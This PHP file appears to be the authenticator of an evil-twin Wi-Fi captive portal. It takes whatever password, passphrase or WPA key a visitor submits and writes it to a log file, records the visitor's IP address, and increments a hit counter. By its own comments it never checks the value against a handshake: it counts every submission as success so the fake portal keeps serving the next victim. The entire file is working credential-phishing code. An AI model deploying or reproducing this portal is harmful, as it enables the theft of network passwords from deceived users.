<?php
  error_reporting(0);

  // Store get & post data to variables.
  $candidate_key_fields = array(
    "password",
    "password1",
    "passphrase",
    "key",
    "key1",
    "wpa",
    "wpa_psw");

  // Get array of keys matching any in $candidate_key_fields.
  $candidate_key_fields_matches = array_intersect_key($_POST, array_flip($candidate_key_fields));

  // Retrieve just the first matched value.
  $candidate_key = reset($candidate_key_fields_matches);

  // The following varible represents the authenticator result.
  // By default, we assume the password is incorrect (value 0).
  // WARNING: The variable below is used by external scripts.
  // That means it MUST be defined before exiting returning.
  $candidate_key_result = 0;

  // Attempt logging only if a key exists. The portal does not check the
  // password against a handshake: every submitted value is saved and counts
  // as success ("2"), so check.php shows final.html and update.php returns
  // true. The portal stays on for the next client.
  if(!empty($candidate_key))
  {
    // Increment hit attempts.
    $page_hits_log_path = ("$COMRADENETWorkspacePath/hit.txt");
    $page_hits = file($page_hits_log_path)[0] + 1;
    $page_hits_log = fopen($page_hits_log_path, "w");
    fputs($page_hits_log, $page_hits);
    fclose($page_hits_log);

    // Password attempt log, written by the authenticator loop.
    // Notice: The value in the string below will be substituted
    // by the script once the autheticator script is deployed.
    $attempt_log_path = "$COMRADENETWorkspacePath/pwdattempt.txt";
    $attempt_log_file = fopen($attempt_log_path, "w");
    fwrite($attempt_log_file, $candidate_key);
    fwrite($attempt_log_file, "\n");
    fclose($attempt_log_file);

    // Client IP log, written by the authenticator loop.
    $clients_IP_log_path = "$COMRADENETWorkspacePath/ip_hits";
    $client_IP = $_SERVER['REMOTE_ADDR'];
    $clients_IP_file = fopen($clients_IP_log_path, "w");
    fwrite($clients_IP_file, $client_IP);
    fclose($clients_IP_file);

    $candidate_key_result = "2";
  }
